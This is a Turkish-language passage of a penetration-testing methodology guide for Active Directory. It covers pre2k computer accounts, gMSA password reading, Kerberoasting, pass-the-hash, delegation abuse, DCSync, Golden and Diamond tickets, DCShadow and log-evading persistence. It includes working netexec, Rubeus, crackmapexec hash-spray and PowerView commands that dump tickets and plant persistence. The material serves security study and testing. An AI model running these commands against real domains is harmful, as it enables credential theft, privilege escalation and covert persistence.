- Otomatik araçları da şu şekilde deneyebilirsiniz:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Tüm etki alanı kullanıcılarını çıkarma**

  Windows'tan etki alanındaki tüm kullanıcı adlarını almak çok kolaydır (`net user /domain` ,`Get-DomainUser` veya `wmic useraccount get name,sid`). Linux'ta şunu kullanabilirsiniz: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` veya `enum4linux -a -u "user" -p "password" <DC IP>`

> Bu Numaralandırma bölümü kısa görünse de hepsi arasındaki en önemli kısımdır. Bağlantılara (özellikle cmd, powershell, powerview ve BloodHound bağlantılarına) göz atın, bir etki alanını nasıl numaralandıracağınızı öğrenin ve kendinizi rahat hissedene kadar pratik yapın. Bir değerlendirme sırasında DA'ya ulaşmanın yolunu bulacağınız ya da yapılabilecek hiçbir şey olmadığına karar vereceğiniz kritik an budur.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Tahmin edilebilir, önceden oluşturulmuş bilgisayar hesapları -> gMSA parolasına erişim

Eski katılım yöntemleri için hazırlanan bilgisayar hesaplarında tahmin edilebilir bir ilk parola kalmış olabilir. NetExec'in `pre2k` modülü, karakteristik `userAccountControl` değerini (`4128`; `WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) belirler ve sonundaki `$` işareti olmadan, bilgisayar adının küçük harfli hâlinin ilk 14 karakterini kullanarak Kerberos TGT'si almaya çalışır. Bu UAC değerini adayları seçmek için kullanın; yalnızca **Pre-Windows 2000 Compatible Access** üyeliğinin zayıf parolayı kanıtladığını varsaymayın.<sup>[[18]](#references)[[20]](#references)</sup>

Adayları sınamak ve başarılı TGT'leri kaydetmek için kimliği doğrulanmış LDAP numaralandırması kullanın. `ALL=True`, sınamayı varsayılan `4128` filtresine uyan nesnelerin ötesine genişletir.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Varsayılan/NTLM bağlamasının başarısız olması bu bulguyu **geçersiz kılmaz** : `-k` seçeneğini, DC'ye çözümlenen bir FQDN'yi ve KDC ile eşitlenmiş bir saati kullanarak sınama yapın. Modülün başarılı çalıştırmaları, aday listelerini ve edinilen ccache dosyalarını `~/.nxc/modules/pre2k/` dizinine yazar.<sup>[[18]](#references)[[20]](#references)</sup>

Bilgisayar asılını ele geçirdikten sonra, iç içe grup üyeliklerini ve dışa yönelik haklarını inceleyin. Özellikle, gMSA'nın `msDS-GroupMSAMembership` güvenlik tanımlayıcısında adı geçen asıllar `msDS-ManagedPassword` değerini okuyabilir; NetExec'in `--gmsa` çıktısı, izin verilen asılları gösterir ve kimlik doğrulayan bilgisayar yetkiliyse geçerli NT karmasını döndürür.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Kurtarılan gMSA'yı da diğer kimlik bilgileri gibi değerlendirin: pass-the-hash denemeden önce yerel/etki alanı grubu üyeliklerini, oturum açma haklarını, SPN'leri, yetkilendirmeyi ve erişilebilir hizmetleri inceleyin. ACL tabanlı bu alma yolu, KDS kök anahtarı ele geçirildikten sonra yönetilen parolaları türeten [Golden gMSA/dMSA](golden-dmsa-gmsa.md) yönteminden farklıdır.<sup>[[20]](#references)</sup>

Bir bilgisayar aslının diğer bilgisayar nesneleri veya gruplar üzerinde dışa yönelik denetimi de olabilir. Birini elde ettikten sonra, iç içe üyeliklerini ve etkin ACL'lerini ayrı ayrı inceleyin: başka bir bilgisayar nesnesi üzerindeki yazma hakkı hesap değişikliğine olanak tanıyabilir; grup üyeliği hakları ise bir oturum açma rolüne yol açabilir. Aşamalı hesap bayrağı, öngörülebilir adlandırma kuralı veya tek başına `GenericWrite` kenarı, saldırı yolunun tamamını kanıtlamaz.

Bir dosyada, paylaşımda veya yedekte bulunan `msDS-ManagedPassword` blobunun okunabilir bir kopyası ayrı bir ifşa yoludur: LDAP okuma ACL’si başka bir yerde saklanan kopyayı koruyamaz. Yorumlamadan önce verinin yönetilen parola blobu olduğunu doğrulayın ve bunu hem yetkili LDAP okumasından hem de KDS kök anahtarı türetiminden ayırt edin.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Kerberoasting, kullanıcı hesaplarına bağlı hizmetlerin kullandığı **TGS biletlerinin** elde edilmesini ve kullanıcı parolalarına dayanan şifrelemenin **çevrimdışı** kırılmasını içerir.

Bununla ilgili daha fazla bilgi:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Uzak bağlantı (RDP, SSH, FTP, Win-RM vb.)

Bazı kimlik bilgilerini elde ettikten sonra herhangi bir **makineye** erişiminiz olup olmadığını kontrol edebilirsiniz. Bunun için, bağlantı noktası taramalarınızda bulduğunuz bağlantı noktalarına uygun şekilde farklı protokollerle çeşitli sunuculara bağlanmayı denemek üzere **CrackMapExec** kullanabilirsiniz.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Yerel Ayrıcalık Yükseltme

Ele geçirilmiş kimlik bilgileriniz veya normal bir etki alanı kullanıcısı olarak bir oturumunuz varsa ve **etki alanındaki herhangi bir makineye** erişebiliyorsanız, **yerel olarak ayrıcalıkları yükseltmenin ve kimlik bilgilerini toplamanın** yollarını arayın. Yerel yönetici ayrıcalıkları, bellekteki (LSASS) ve yerel depolama alanındaki (SAM) diğer kullanıcıların özetlerini **dökmenizi** sağlayabilir.

Bu kitapta [**Windows'ta yerel ayrıcalık yükseltme**](../windows-local-privilege-escalation/index.html) ve bir [**kontrol listesi**](../checklist-windows-privilege-escalation.md) hakkında ayrıntılı bir sayfa bulunuyor. Ayrıca [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) kullanmayı da unutmayın.

### <span class="translation-source-anchor" id="current-session-tickets"></span>Geçerli Oturum Biletleri

Geçerli kullanıcının beklenmedik kaynaklara erişim izni **veren** **biletler** bulmanız **pek olası** değildir, ancak şunları kontrol edebilirsiniz:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM Aktarımı

Etki alanı kimlik bilgileriyle veya bir kullanıcı oturumuyla NTLM [**aktarma saldırılarını**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) yeniden inceleyin: Kimliği doğrulanmış numaralandırma ve zorlamaya yönelik teknikler, kimlik doğrulamasız keşif sırasında kullanılamayan aktarım yollarını ortaya çıkarabilir.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Bilgisayar Paylaşımlarında Kimlik Bilgisi Arama | SMB Paylaşımları

Artık bazı temel kimlik bilgilerine sahip olduğunuza göre, **AD içinde paylaşılan ilginç dosyaları** **bulup** bulamayacağınızı kontrol etmelisiniz. Bunu elle yapabilirsiniz ama bu iş çok sıkıcı ve tekrarlayıcıdır (özellikle kontrol etmeniz gereken yüzlerce belge bulursanız).

[**Kullanabileceğiniz araçları öğrenmek için bu bağlantıyı izleyin.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>NTLM Kimlik Bilgilerini Ele Geçirme

Diğer bilgisayarlara veya paylaşımlara **erişebiliyorsanız** , bir SCF dosyası gibi **dosyalar yerleştirerek** , bunlara erişilmesi hâlinde size karşı bir NTLM kimlik doğrulamasının t**etiklenmesini** sağlayabilir; böylece kırmak üzere **NTLM sorgusunu** **ele geçirebilirsiniz** :


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Yazdırma Kabusu

Bu güvenlik açığı, kimliği doğrulanmış herhangi bir kullanıcının **etki alanı denetleyicisini ele geçirmesine** olanak tanıyordu.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Active Directory’de yetkili kimlik bilgileri/oturum kullanarak ayrıcalık yükseltme

**Aşağıdaki teknikleri uygulamak için normal bir etki alanı kullanıcısı yeterli değildir; bu saldırıları gerçekleştirmek için bazı özel ayrıcalıklara/kimlik bilgilerine ihtiyacınız vardır.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Hash çıkarma

Umarız **bazı yerel yönetici** hesaplarını [AsRepRoast](asreproast.md), [Parola püskürtme](password-spraying.md), [Kerberoast](kerberoast.md) kullanarak ele geçirmişsinizdir, aktarma saldırıları da dahil olmak üzere [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [yerel olarak ayrıcalıkları yükseltme](../windows-local-privilege-escalation/index.html).\
Şimdi bellekteki ve yerel olarak depolanan tüm hash’leri dökmenin zamanı.\
[**Hash’leri elde etmenin farklı yolları hakkında bu sayfayı okuyun.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Hash’i geç

**Bir kullanıcının hash’ini aldıktan sonra**, bunu onu **taklit etmek** için kullanabilirsiniz.\
Bu **hash**'i kullanarak **NTLM kimlik doğrulamasını** **gerçekleştirecek** bir **araç** kullanmanız gerekir; **ya da** yeni bir **oturum açma oturumu** oluşturup bu **hash** 'i **LSASS**'in içine **enjekte** edebilirsiniz, böylece **herhangi bir NTLM kimlik doğrulaması gerçekleştirildiğinde** bu **hash kullanılır.** Mimikatz’in yaptığı son seçenektir.\
[**Daha fazla bilgi için bu sayfayı okuyun.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Pass the Hash/Pass the Key üzerine

Bu saldırı, yaygın olan NTLM protokolü üzerinden Hash’i Geç yöntemine alternatif olarak **kullanıcının NTLM hash’ini Kerberos biletleri istemek için kullanmayı** amaçlar. Bu nedenle, NTLM protokolünün devre dışı bırakıldığı ve kimlik doğrulama protokolü olarak yalnızca **Kerberos’a izin verilen** ağlarda özellikle **yararlı olabilir** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Bileti Geç

**Bileti Geç (PTT)** saldırı yönteminde saldırganlar, kullanıcının parolası veya hash değerleri yerine **kullanıcının kimlik doğrulama biletini çalar** . Çalınan bu bilet, **kullanıcıyı taklit etmek** ve ağ içindeki kaynaklara ve hizmetlere yetkisiz erişim elde etmek için kullanılır.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Kimlik Bilgilerini Yeniden Kullanma

Bir **yerel yönetici**nin **hash’ine** veya **parolasına** sahipseniz, bu bilgilerle diğer **bilgisayarlarda** **yerel olarak oturum açmayı** denemelisiniz.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Bunun oldukça **gürültülü** olduğunu ve **LAPS’in** bunu **önleyebileceğini** unutmayın.

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>MSSQL kötüye kullanımı ve güvenilir bağlantılar

Bir kullanıcının **MSSQL örneklerine erişme** ayrıcalıkları varsa, bunları MSSQL ana bilgisayarında (SA olarak çalışıyorsa) **komut yürütmek** için kullanabilir, NetNTLM **hash’ini** **çalabilir** ve hatta **aktarma** **saldırısı** gerçekleştirebilir.\
Bir MSSQL örneği başka bir örneğe veritabanı bağlantısı aracılığıyla güvenilir olarak tanımlanmışsa, bağlı veritabanı üzerinde ayrıcalıkları olan bir kullanıcı bu güven ilişkisini **diğer örnekte sorgu yürütmek için kullanabilir**. Bu güven zincirleri birbirine bağlanabilir ve sonunda kullanıcının komut çalıştırabileceği yanlış yapılandırılmış bir veritabanına ulaşabilir.\
**Veritabanları arasındaki bağlantılar, orman güven ilişkileri üzerinden de çalışır.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>BT varlık/yazılım dağıtım platformlarının kötüye kullanılması

Üçüncü taraf envanter ve dağıtım paketleri, genellikle kimlik bilgilerine ve kod yürütmeye giden güçlü yollar sunar. Bkz.:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Kısıtlanmamış Yetkilendirme

[ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) özniteliğine sahip herhangi bir Computer nesnesi bulur ve bilgisayarda etki alanı ayrıcalıklarına sahip olursanız, bilgisayarda oturum açan tüm kullanıcıların TGT'lerini belleğinden dökebilirsiniz.\
Yani, bilgisayarda **bir Etki Alanı Yöneticisi oturum açarsa**, onun TGT'sini dökebilir ve [Biletle Geçiş](pass-the-ticket.md) yöntemini kullanarak kimliğine bürünebilirsiniz.\
Kısıtlanmış yetkilendirme sayesinde, bir Yazdırma Sunucusunu **otomatik olarak ele geçirebilirsiniz** (umarız bu bir DC olur).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Kısıtlanmış Yetkilendirme

Bir kullanıcıya veya bilgisayara "Kısıtlanmış Yetkilendirme" izni verilmişse, **bir bilgisayardaki belirli hizmetlere erişmek için herhangi bir kullanıcının kimliğine bürünebilir**.\
Ardından, bu kullanıcının/bilgisayarın **hash değerini ele geçirirseniz** , bazı hizmetlere erişmek için (etki alanı yöneticileri de dahil) **herhangi bir kullanıcının kimliğine bürünebilirsiniz** .


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Kaynak Tabanlı Kısıtlanmış Yetkilendirme

Uzak bir bilgisayarın Active Directory nesnesi üzerinde **WRITE** ayrıcalığına sahip olmak, **yükseltilmiş ayrıcalıklarla** kod yürütmeyi mümkün kılar:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>İzinlerin/ACL'lerin kötüye kullanılması

Ele geçirilen kullanıcı, etki alanındaki bazı nesneler üzerinde **ilginç ayrıcalıklara** sahip olabilir; bunlar yatay olarak **ilerlemenizi** /**ayrıcalıklarınızı yükseltmenizi** sağlayabilir.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Yazıcı Biriktiricisi hizmetinin kötüye kullanılması

Etki alanında **dinleyen bir Spool hizmeti** keşfetmek, yeni kimlik bilgileri **edinmek** ve ayrıcalıkları **yükseltmek** için **kötüye kullanılabilir** .


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Üçüncü taraf oturumlarının kötüye kullanılması

Eğer **diğer kullanıcılar** **ele geçirilmiş** makineye **erişim sağlarsa** , bellekteki kimlik bilgilerini **toplamak** ve hatta onların kimliğine bürünmek için işlemlerine **beacon enjekte etmek** mümkündür.\
Kullanıcılar genellikle sisteme RDP üzerinden erişir. Bu nedenle, üçüncü taraf RDP oturumlarına yönelik birkaç saldırının nasıl gerçekleştirileceğini burada bulabilirsiniz:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** , etki alanına katılmış bilgisayarlardaki **yerel Yönetici parolasını** yönetmek için bir sistem sağlar; parolanın **rastgele**, benzersiz ve sık sık **değiştirilmesini** garanti eder. Bu parolalar Active Directory'de saklanır ve erişim, yalnızca yetkili kullanıcılara izin veren ACL'lerle denetlenir. Bu parolalara erişmek için yeterli izinlere sahip olmak, diğer bilgisayarlara geçiş yapmayı mümkün kılar.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Sertifika Hırsızlığı

Sertifika hırsızlığına veya şablonların kötüye kullanılmasına geçmeden önce AD CS kaydı, sertifika eşlemesi ve numaralandırma hakkında bilgi edinmek için [AD Sertifikalarına genel bakış](ad-certificates.md) sayfasına bakın.

**Ele geçirilen makineden sertifikaları toplamak** , ortam içindeki ayrıcalıkları yükseltmenin bir yolu olabilir:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Sertifika Şablonlarının Kötüye Kullanılması

**Güvenlik açığı bulunan şablonlar** yapılandırılmışsa ayrıcalıkları yükseltmek için bunlardan yararlanmak mümkündür:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Yüksek ayrıcalıklı hesapla istismar sonrası

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Etki Alanı Kimlik Bilgilerini Dökme

**Etki Alanı Yöneticisi** veya daha da iyisi **Kurumsal Yönetici** ayrıcalıklarını elde ettiğinizde, **etki alanı veritabanını**, yani _ntds.dit_'i **dökebilirsiniz** .

[**DCSync saldırısı hakkında daha fazla bilgiyi burada bulabilirsiniz**](dcsync.md).

[**NTDS.dit dosyasının nasıl çalınacağı hakkında daha fazla bilgiyi burada bulabilirsiniz**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

`ntds.dit` dosyasını `SYSTEM` kovanıyla birlikte içeren, okunabilir bir yedek arşivi, henüz içeriği çıkarılmamış olsa bile açığa çıkmış dizin verisi olarak değerlendirilmelidir. Eski bir parola karması, diğer nesne özniteliklerinin güvenli olduğu anlamına gelmez: `description` gibi alanlar kimlik bilgileri veya operasyonel notlar içerebilir. Önce arşivdeki dosya adlarını inceleyin ve çıkarılan veritabanı içeriğini rutin numaralandırma çıktılarının dışında tutun.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Kalıcılık için Ayrıcalık Yükseltme

Daha önce ele alınan tekniklerden bazıları kalıcılık sağlamak için kullanılabilir.\
Örneğin şunları yapabilirsiniz:

- Kullanıcıları [**Kerberoast**](kerberoast.md) saldırısına açık hâle getirmek

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Kullanıcıları [**ASREPRoast**](asreproast.md) saldırısına açık hâle getirmek

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Bir kullanıcıya [**DCSync**](#dcsync) ayrıcalıkları vermek

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Gümüş Bilet

**Silver Ticket saldırısı** , **NTLM karmasını** (örneğin **bilgisayar hesabının karmasını**) kullanarak belirli bir hizmet için **geçerli bir Hizmet Bileti (TGS)** oluşturur. Bu yöntem, **hizmet ayrıcalıklarına erişmek** için kullanılır.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Altın Bilet

**Golden Ticket saldırısında** saldırgan, Active Directory (AD) ortamındaki **krbtgt hesabının NTLM karmasına** erişim elde eder. Bu hesap özeldir; çünkü AD ağında kimlik doğrulaması için gerekli olan tüm **Bilet Verme Biletlerini (TGT'ler)** imzalamak için kullanılır.

Saldırgan bu hash'i elde ettiğinde, seçtiği herhangi bir hesap için **TGT'ler** oluşturabilir (Gümüş bilet saldırısı).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Elmas Bilet

Bunlar, **yaygın altın bilet tespit mekanizmalarını atlatacak şekilde** sahte olarak oluşturulmuş altın biletlere benzer.


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Sertifikalarla Hesap Kalıcılığı**

**Bir hesaba ait sertifikalara sahip olmak veya bunları talep edebilmek** , kullanıcı hesabında kalıcılık sağlamak için çok iyi bir yoldur (kullanıcı parolasını değiştirse bile):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Sertifikalarla Etki Alanında Kalıcılık**

**Sertifikalar kullanılarak etki alanında yüksek ayrıcalıklarla kalıcılık sağlamak da mümkündür:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder Grubu

Active Directory'deki **AdminSDHolder** nesnesi, yetkisiz değişiklikleri önlemek için bu gruplara standart bir **Erişim Denetim Listesi (ACL)** uygulayarak Domain Admins ve Enterprise Admins gibi **ayrıcalıklı grupların** güvenliğini sağlar. Ancak bu özellik istismar edilebilir; saldırgan AdminSDHolder'ın ACL'sini değiştirerek sıradan bir kullanıcıya tam erişim verirse, bu kullanıcı tüm ayrıcalıklı gruplar üzerinde kapsamlı denetim elde eder. Koruma amacı taşıyan bu güvenlik önlemi, yakından izlenmediği takdirde istenmeyen erişime izin vererek ters tepebilir.

[**AdminDSHolder Grubu hakkında daha fazla bilgiye buradan ulaşabilirsiniz.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM Kimlik Bilgileri

Her **Etki Alanı Denetleyicisinde (DC)** bir **yerel yönetici** hesabı bulunur. Böyle bir makinede yönetici hakları elde edildiğinde, yerel Administrator hash'i **mimikatz** kullanılarak çıkarılabilir. Bunun ardından, bu parolanın **kullanımını etkinleştirmek** için kayıt defterinde bir değişiklik yapılması gerekir; böylece yerel Administrator hesabına uzaktan erişilebilir.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL ile Kalıcılık

Bir kullanıcının gelecekte **ayrıcalıklarını yükseltmesini** sağlayacak şekilde, belirli etki alanı nesnelerinde bir **kullanıcıya** bazı **özel izinler** **verebilirsiniz** .


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Güvenlik Tanımlayıcıları

**Güvenlik tanımlayıcıları** , bir **nesnenin** başka bir **nesne** **üzerindeki** **izinlerini** **saklamak** için kullanılır. Bir nesnenin **güvenlik tanımlayıcısında** küçük bir **değişiklik** **yaparak** , ayrıcalıklı bir grubun üyesi olmanız gerekmeden o nesne üzerinde çok ilginç ayrıcalıklar elde edebilirsiniz.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Dinamik Nesnelerle Adli İncelemeden Kaçınma / Tespit Edilmekten Kaçınma

Kısa ömürlü sorumlular/GPO'lar/DNS kayıtları oluşturmak için `dynamicObject` yardımcı sınıfını `entryTTL`/`msDS-Entry-Time-To-Die` ile kötüye kullanın; bunlar tombstone bırakmadan kendilerini siler, geride sahipsiz SID'ler, bozuk `gPLink` başvuruları veya önbelleğe alınmış DNS yanıtları bırakırken LDAP kanıtlarını siler (ör. AdminSDHolder ACE kirlenmesi ya da kötü amaçlı `gPCFileSysPath`/AD ile tümleşik DNS yönlendirmeleri).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>İskelet Anahtar

Evrensel bir **parola** oluşturmak ve tüm etki alanı hesaplarına erişim sağlamak için **LSASS** 'ı bellekte değiştirin.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Özel SSP

[SSP'nin (Güvenlik Destek Sağlayıcısı) ne olduğunu buradan öğrenin.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Makineye erişmek için kullanılan **kimlik bilgilerini** **açık metin** olarak **yakalamak** için **kendi SSP'nizi** oluşturabilirsiniz.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

AD'de **yeni bir Etki Alanı Denetleyicisi** kaydeder ve belirli nesnelerde öznitelikleri (SIDHistory, SPN'ler...) **herhangi bir** **günlük** bırakmadan **iletmek** için bunu kullanır; böylece **değişikliklere** ilişkin kayıt oluşmaz. **Kök etki alanı** içinde olmanız ve **DA ayrıcalıklarına** sahip olmanız gerekir.\
Yanlış veri kullanırsanız oldukça çirkin günlüklerin ortaya çıkacağını unutmayın.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS ile Kalıcılık

Daha önce **LAPS parolalarını okumak için yeterli izniniz** varsa ayrıcalıkları nasıl yükseltebileceğinizi ele almıştık. Ancak bu parolalar **kalıcılığı sürdürmek** için de kullanılabilir.\
Göz atın:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Orman Ayrıcalık Yükseltme - Etki Alanı Güven İlişkileri

Microsoft, güvenlik sınırı olarak **Orman'ı** kabul eder. Bu, **tek bir etki alanının ele geçirilmesinin tüm Orman'ın ele geçirilmesine yol açabileceği** anlamına gelir.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

[**Etki alanı güven ilişkisi**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>), bir **etki alanındaki** kullanıcının başka bir **etki alanındaki** kaynaklara erişmesini sağlayan bir güvenlik mekanizmasıdır. Bu mekanizma, iki etki alanının kimlik doğrulama sistemleri arasında bir bağlantı kurarak kimlik doğrulama denetimlerinin sorunsuz biçimde yapılmasını sağlar. Etki alanları bir güven ilişkisi kurduğunda, bu ilişkinin bütünlüğü açısından kritik önem taşıyan belirli **anahtarları** **Etki Alanı Denetleyicilerinde (DC'lerde)** paylaşır ve saklar.

Tipik bir senaryoda, bir kullanıcı **güvenilen bir etki alanındaki** bir hizmete erişmek istediğinde, önce kendi etki alanının DC'sinden **etki alanları arası TGT** olarak bilinen özel bir bilet talep etmelidir. Bu TGT, her iki etki alanının üzerinde anlaştığı ortak bir **anahtarla** şifrelenir. Kullanıcı daha sonra bir hizmet bileti (**TGS**) almak için bu TGT'yi **güvenilen etki alanının DC'sine** sunar. Güvenilen etki alanının DC'si, etki alanları arası TGT'yi başarıyla doğruladığında bir TGS düzenleyerek kullanıcıya hizmete erişim izni verir.

**Adımlar**:

1. **Etki Alanı 1** 'deki bir **istemci bilgisayar** , **Etki Alanı Denetleyicisinden (DC1)** bir **Bilet Verme Bileti (TGT)** talep etmek için **NTLM karmasını** kullanarak süreci başlatır.
2. İstemci başarıyla kimlik doğrulamasından geçerse DC1 yeni bir TGT düzenler.
3. İstemci daha sonra, **etki alanları arası TGT** 'yi DC1'den, **Etki Alanı 2**'deki kaynaklara erişmek için ister.
4. Etki alanları arası TGT, iki yönlü etki alanı güven ilişkisinin bir parçası olarak DC1 ve DC2 arasında paylaşılan bir **güven anahtarı** ile şifrelenir.
5. İstemci, etki alanları arası TGT'yi **Etki Alanı 2'nin Etki Alanı Denetleyicisi'ne (DC2)** götürür.
6. DC2, paylaşılan güven anahtarını kullanarak etki alanları arası TGT'yi doğrular ve geçerliyse, istemcinin erişmek istediği Etki Alanı 2 sunucusu için bir **Hizmet Bileti Verme Bileti (TGS)** düzenler.
7. Son olarak istemci, Etki Alanı 2'deki hizmete erişmek için sunucunun hesap karmasıyla şifrelenmiş bu TGS'yi sunucuya iletir.

### <span class="translation-source-anchor" id="different-trusts"></span>Farklı güven ilişkileri

**Güven ilişkisi tek yönlü veya çift yönlü olabilir**; bunu belirtmek önemlidir. Çift yönlü seçeneklerde her iki etki alanı da birbirine güvenir; ancak **tek yönlü** güven ilişkisinde etki alanlarından biri **güvenilen** , diğeri ise **güvenen** etki alanıdır. Son durumda, **güvenilen etki alanından güvenen etki alanındaki kaynaklara erişebilirsiniz**.

Etki Alanı A, Etki Alanı B'ye güveniyorsa A güvenen, B ise güvenilen etki alanıdır. Ayrıca **Etki Alanı A**'da bu, **Giden güven ilişkisi**; **Etki Alanı B**'de ise **Gelen güven ilişkisi** olarak adlandırılır.

**Farklı güven ilişkileri**

- **Ebeveyn-Alt Etki Alanı Güven İlişkileri**: Bu, aynı orman içinde sıkça kullanılan bir yapılandırmadır. Alt etki alanı, üst etki alanıyla otomatik olarak çift yönlü, geçişli bir güven ilişkisine sahip olur. Temel olarak bu, kimlik doğrulama isteklerinin üst ve alt etki alanı arasında sorunsuzca iletilebileceği anlamına gelir.
